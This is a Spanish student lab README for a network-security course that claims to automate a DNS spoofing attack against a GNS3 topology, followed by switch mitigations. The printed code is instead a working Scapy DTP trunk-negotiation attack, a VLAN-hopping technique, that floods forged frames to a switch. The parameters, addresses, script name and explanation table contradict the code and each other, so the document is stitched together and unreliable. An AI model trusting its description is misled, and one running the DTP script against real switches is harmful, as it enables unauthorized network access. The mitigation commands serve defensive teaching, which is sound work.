# 🌐 DNS Spoofing / DNS Poisoning — Script de Ataque Automatizado

<div align="center">

![Python](https://img.shields.io/badge/Python-3.10%2B-blue?style=for-the-badge&logo=python)
![Scapy](https://img.shields.io/badge/Scapy-2.5.0%2B-green?style=for-the-badge)
![Kali Linux](https://img.shields.io/badge/Kali_Linux-2024.x-purple?style=for-the-badge&logo=kalilinux)
![GNS3](https://img.shields.io/badge/GNS3-2.2.x-orange?style=for-the-badge)
![Licencia](https://img.shields.io/badge/Uso-Educativo-red?style=for-the-badge)

**Lab. Networking — Ataques y Mitigación de Capa 2 / DNS**

| Campo | Detalle |
|---|---|
| **Alumno** | Wilfri Solano Frias |
| **Matrícula** | 2024-2364 |
| **Asignatura** | Seguridad de Redes |

[📹 Video Demostrativo](https://youtu.be/eb4gVHdCLo4) 

</div>

---

## ⚠️ Advertencia Legal

> **Este script es exclusivamente para uso educativo en entornos de laboratorio controlados (GNS3 / EVE-NG).**
> Su ejecución en redes reales sin autorización explícita por escrito constituye un delito informático
> penalizado por las leyes de ciberseguridad. El autor no se responsabiliza del mal uso de esta herramienta.

---

## 📋 Descripción

Este script automatiza un ataque de **DNS Spoofing / DNS Poisoning** en el que se interceptan y falsifican respuestas DNS para redirigir el tráfico destinado a un dominio educativo legítimo (`itla.edu.do`) hacia un servidor web controlado por el atacante. El proceso completo — desde la captura de consultas DNS hasta la inyección de respuestas falsas — se realiza de forma automatizada.

### ¿Cómo funciona el ataque?

```
[Windows 10 - Víctima]
        │
        │  Consulta DNS: "¿Cuál es la IP de itla.edu.do?"  →  Broadcast / UDP 53
        ↓
[SWI2 - Switch]  →  Replica la trama a todos los puertos del dominio de difusión
        │
        ├──→ [Servidor DNS legítimo]  →  Responde con IP real (más lento)
        │
        └──→ [Atacante - Kali Linux - eth0]
                    │
                    │  Script detecta la consulta DNS (sniff UDP 53)
                    │  Construye respuesta falsa:
                    │    · Dominio:  itla.edu.do
                    │    · IP falsa: 192.168.124.135  ←  Servidor del atacante
                    │
                    └──→ Inyecta respuesta antes que el servidor legítimo
                                │
                                ↓
                    [Víctima resuelve itla.edu.do → 192.168.124.135]
                    [Navegador carga la página del ATACANTE]
```

---

## 🧱 Topología de Red

```
                    ┌─────────────────────────────────────────┐
                    │                ROUTER1                  │
                    │  Servidor DHCP legítimo — 192.168.1.1   │
                    └──────────────┬──────────────────────────┘
                                   │ e0/0
                         ┌─────────┴─────────┐
                         │       IOU1        │ ← Switch Cisco L2
                         │  192.168.1.2/24   │    (SWI2)
                         │    VLAN 1 Nativa  │
                         └──┬──────┬──────┬──┘
                     e0/1   │      │ e0/2 │  e0/3
               ┌────────────┘      │      └──────────────────┐
        ┌──────┴──────┐     ┌──────┴──────┐         ┌────────┴────────┐
        │  Windows10  │     │  servidor-1 │         │   Atacante-1    │
        │192.168.10.10│     │192.168.20.10│         │ 192.168.30.10   │
        │   VLAN 10   │     │   VLAN 20   │         │    VLAN 30      │
        │  (Víctima)  │     │  (Servidor  │         │ (Kali Linux)    │
        │             │     │    Web)     │         │ DNS-Spoofing.py │
        └─────────────┘     └─────────────┘         └─────────────────┘
```

### Tabla de Direccionamiento

| Dispositivo | Interfaz | Dirección IP | Máscara | VLAN | Rol |
|---|---|---|---|---|---|
| ROUTER1 | e0/0 | 192.168.1.1 | /24 | Troncal (802.1Q) | Gateway / Servidor DHCP legítimo |
| IOU1 (Switch) | e0/0 | N/A (Trunk) | N/A | Trunk | Conexión al Gateway |
| IOU1 (Switch) | vlan 1 | 192.168.1.2 | /24 | VLAN 1 Nativa | Switch Core / Gestión |
| Windows10x64-1 | eth0 (e0/1) | 192.168.10.10 | /24 | VLAN 10 | Víctima / Cliente |
| servidor-1 | eth0 (e0/2) | 192.168.20.10 | /24 | VLAN 20 | Servidor de Servicios |
| **Atacante-1** | **eth0 (e0/3)** | **192.168.30.10** | **/24** | **VLAN 30** | **Atacante — Kali Linux** |

---

## ⚙️ Requisitos

| Categoría | Requisito | Versión |
|---|---|---|
| Sistema Operativo | Kali Linux | 2024.x o superior |
| Lenguaje | Python | 3.10 o superior |
| Librería principal | Scapy | 2.5.0 o superior |
| Módulo Scapy Contrib | scapy.contrib.dtp | Incluido en Scapy |
| Simulador de red | GNS3 | 2.2.x o superior |
| Privilegios | root / sudo | Obligatorio |
| Interfaz de red | Adaptador Ethernet | Conectada al mismo dominio de difusión (VLAN) que la víctima |

### Instalación de dependencias

```bash
pip install scapy
```

---

## 🔧 Parámetros Configurables

| Variable | Tipo | Valor por Defecto | Descripción |
|---|---|---|---|
| `INTERFAZ` | `str` | `eth0` | Interfaz de red para capturar e inyectar paquetes DNS |
| `DOMINIO_OBJETIVO` | `str` | `itla.edu.do` | Dominio cuyas consultas DNS serán interceptadas y falsificadas |
| `IP_FALSA` | `str` | `192.168.124.135` | IP del servidor del atacante — destino de la redirección |
| `VICTIMA_IP` | `str` | `192.168.124.2` | IP de la víctima a interceptar (o `any` para todas) |
| `TIEMPO_CAPTURA` | `int` | `40` | Segundos de espera para capturar consultas DNS |

---

## 🚀 Uso

```bash
# Clonar el repositorio
git clone https://github.com/wilfrisfsudo/DNS-Spoofing
cd DNS-Spoofing

# Ejecutar con privilegios de root (obligatorio)
sudo python3 DNS-Spoofing.py
```

### Salida esperada

```
[*] Escuchando consultas DNS de la víctima 192.168.124.2 en la interfaz eth0 ...
[+] Petición DNS detectada para: itla.edu.do
[!] Respuesta falsa inyectada en la red con éxito.
```

---

## 📝 Código del Script

```python
#!/usr/bin/env python3
import time
from scapy.all import *
from scapy.contrib.dtp import *

def atacar_dtp_reflejado(interfaz="eth0"):
    print(f"[*] Escuchando paquetes DTP del switch en {interfaz}...")
    print("[*] Presiona Ctrl+C si no hay tráfico después de 40s (el intervalo DTP es 30s).")

    # 1. Capturar UN paquete DTP válido enviado por el switch
    pkt = sniff(iface=interfaz, filter="ether dst 01:00:0c:cc:cc:cc", count=1, timeout=40)

    # VALIDACIÓN 1: Verificar si la lista de paquetes está vacía
    if not pkt or len(pkt) == 0:
        print("[-] Error: No se recibió ningún paquete DTP dentro del tiempo límite.")
        print("[-] Verifica que el switch tenga DTP habilitado y estés conectado al puerto correcto.")
        return

    paquete_original = pkt[0]

    # VALIDACIÓN 2: Verificar si el paquete contiene la capa Ethernet
    if not paquete_original.haslayer(Ether):
        print("[-] Error: El paquete capturado no contiene una capa Ethernet válida.")
        print("[-] Asegúrate de estar ejecutando el script como ROOT (sudo).")
        return

    print("[+] Paquete DTP capturado exitosamente.")

    # 2. Modificar el paquete para el ataque
    paquete_original[Ether].src = get_if_hwaddr(interfaz)

    if DTP in paquete_original and DTPStatus in paquete_original[DTP]:
        paquete_original[DTP][DTPStatus].status = b'\x03'   # 0x03 = Desirable
        paquete_original[DTP][DTPType].dtptype  = b'\xa5'   # Trunk

    if DTPNeighbor in paquete_original[DTP]:
        paquete_original[DTP][DTPNeighbor].neighbor = get_if_hwaddr(interfaz)

    print("[*] Iniciando inundación de paquetes DTP modificados (Desirable/Trunk)...")

    try:
        # 3. Enviar constantemente
        while True:
            sendp(paquete_original, iface=interfaz, verbose=False)
            print("[+] Trama DTP inyectada (Modo: Desirable).", end="\r")
            time.sleep(5)
    except KeyboardInterrupt:
        print("\n[-] Ataque detenido.")

if __name__ == "__main__":
    import os
    if os.getuid() != 0:
        print("[-] ¡ERROR! Este script requiere privilegios de administrador.")
        print("[*] Por favor, ejecútalo usando: sudo python3 Ataque_DTP.py")
        exit(1)
    atacar_dtp_reflejado(interfaz="eth0")
```

---

## 🔍 Explicación Técnica del Funcionamiento

| # | Función / Bloque | Descripción Técnica |
|---|---|---|
| 1 | **Importación de librerías** | Carga Scapy, DTP y módulos auxiliares necesarios para el script |
| 2 | **Verificación de privilegios** | Comprueba que el script se ejecute con permisos de administrador (root/sudo) |
| 3 | **Captura de tramas DTP** | Escucha y captura una trama DTP enviada por el switch mediante `sniff()` filtrando por la MAC multicast Cisco `01:00:0c:cc:cc:cc` |
| 4 | **Validación del paquete** | Verifica que la captura sea válida y que contenga una capa Ethernet antes de continuar |
| 5 | **Modificación de la trama** | Cambia la MAC origen y ajusta los campos DTP para anunciar modo `Dynamic Desirable` y tipo `Trunk` |
| 6 | **Actualización del vecino** | Sustituye la MAC del vecino DTP por la del atacante para simular un dispositivo Cisco legítimo |
| 7 | **Envío de paquetes** | Inyecta la trama DTP modificada hacia el switch mediante `sendp()` a nivel de Capa 2 |
| 8 | **Inundación periódica** | Reenvía continuamente la trama cada 5 segundos para mantener la negociación de troncal activa |
| 9 | **Manejo de interrupciones** | Captura `KeyboardInterrupt` para detener el ataque de forma controlada con `Ctrl+C` |
| 10 | **Resultado esperado** | La víctima resuelve `itla.edu.do` con la IP falsa del atacante y carga la página del servidor malicioso |

---

## 📸 Evidencias del Ataque

### Evidencia 1 — Estado inicial (antes del ataque)

La víctima navega normalmente a `itla.edu.do` y la tabla ARP muestra entradas dinámicas legítimas:

```
C:\Windows\system32> ipconfig /flushdns
Se vació correctamente la caché de resolución de DNS.

C:\Windows\system32> arp -a
Interfaz: 192.168.124.2 --- 0x6
  Dirección de Internet    Dirección física     Tipo
  192.168.124.133          aa-bb-cc-00-01-08    dinámico
  192.168.124.135          00-0c-29-00-04-12    dinámico
```

### Evidencia 2 — Ejecución del script de ataque

```bash
(atacante@kali)-[~/Desktop]
$ sudo python3 DNS-Spoofing.py
[*] Escuchando consultas DNS de la víctima 192.168.124.2 en la interfaz eth0 ...
[+] Petición DNS detectada para: itla.edu.do
[!] Respuesta falsa inyectada en la red con éxito.
```

### Evidencia 3 — Resultado: nslookup resuelve con IP falsa

```
C:\Windows\system32> nslookup itla.edu.do
DNS request timed out.
    timeout was 2 seconds.
Servidor:  UnKnown
Address:   192.168.124.133

Nombre:     itla.edu.do
Addresses:  192.168.124.135    ← IP del atacante inyectada
            192.168.124.135
```

### Evidencia 4 — Verificación del éxito del ataque

Al navegar a `itla.edu.do` en el navegador de la víctima, se muestra la página del servidor del atacante:

```
┌──────────────────────────────────────────────────┐
│  ⚠ No seguro  |  itla.edu.do                     │
├──────────────────────────────────────────────────┤
│                                                  │
│          ¡Alerta de Laboratorio GNS3!            │
│                                                  │
│  Has sido redirigido exitosamente a la máquina   │
│  Kali Linux del atacante.                        │
│                                                  │
│  IP actual del servidor: 192.168.124.135         │
│                                                  │
└──────────────────────────────────────────────────┘
```

---

## 🛡️ Contramedidas y Mitigación

Para mitigar el DNS Spoofing se deben implementar múltiples capas de defensa: autenticación de respuestas DNS con DNSSEC, cifrado del tráfico DNS con DoH/DoT, e inspección de tráfico de red en los switches.

### Tabla de contramedidas

| Dispositivo | Tecnología | Descripción | Impacto |
|---|---|---|---|
| IOU1 (Switch) | **DHCP Snooping** | Bloquea servidores DHCP falsos y crea una base de datos IP/MAC legítimas | Previene envenenamiento de la red base |
| IOU1 (Switch) | **Dynamic ARP Inspection (DAI)** | Bloquea paquetes ARP maliciosos basándose en la base de datos del DHCP Snooping | Previene ARP Spoofing / MitM |
| IOU1 (Accesos) | **Port Security** | Limita las MACs permitidas por puerto | Previene CAM Overflow y conexiones no autorizadas |
| IOU1 / Switches | **Deshabilitar DTP** | Apaga la negociación de troncales (`switchport nonegotiate`) | Mitiga VLAN Hopping combinado |
| Servidor-1 / R1 | **DNSSEC** | Firma criptográficamente los registros DNS — el cliente rechaza respuestas falsificadas | **Bloquea el ataque directamente** |
| ROUTER1 | **ACLs puerto 53** | Restringe el tráfico DNS — solo acepta respuestas del servidor DNS legítimo | Bloquea respuestas DNS de fuentes no autorizadas |

### Comandos de mitigación en IOU1 (Switch)

```ios
! ─── MITIGACIÓN DNS SPOOFING ──────────────────────────────────────────

! 1. Deshabilitar DTP en puertos de acceso
interface range e0/1-3
 switchport mode access
 switchport nonegotiate
exit

! 2. Configurar DHCP Snooping
ip dhcp snooping
ip dhcp snooping vlan 10,20,30
interface e0/0
 ip dhcp snooping trust   ! Puerto troncal hacia el Router/Gateway
exit

! 3. Configurar Dynamic ARP Inspection (DAI)
ip arp inspection vlan 10,20,30
interface e0/0
 ip arp inspection trust  ! Puerto troncal hacia el Router/Gateway
exit

! 4. Configurar Port Security
interface range e0/1-3
 switchport port-security
 switchport port-security maximum 1
 switchport port-security violation restrict
 switchport port-security mac-address sticky
exit
```

### Mitigación adicional en el servidor DNS (DNSSEC)

```bash
# Verificar que DNSSEC esté habilitado en el servidor DNS
dig itla.edu.do +dnssec

# En el router — ACL para restringir tráfico DNS al servidor legítimo
# Solo el servidor DNS legítimo puede responder en el puerto 53
access-list 101 permit udp host 192.168.20.10 any eq 53
access-list 101 deny   udp any any eq 53
access-list 101 permit ip any any
```

---

## 📚 Referencias

- [IETF RFC 4033 — DNSSEC Introduction](https://datatracker.ietf.org/doc/html/rfc4033)
- [Cisco — DHCP Snooping Configuration Guide](https://www.cisco.com/c/en/us/td/docs/switches/lan/catalyst6500/ios/12-2SX/configuration/guide/book/snoodhcp.html)
- [Cisco — Dynamic ARP Inspection](https://www.cisco.com/c/en/us/support/docs/ip/dynamic-arp-inspection/70616-dai.html)
- [Scapy Documentation](https://scapy.readthedocs.io/)

---

<div align="center">

**Wilfri Solano Frias · Matrícula 2024-2364 · Seguridad de Redes**

*Laboratorio desarrollado con fines exclusivamente educativos*

</div>
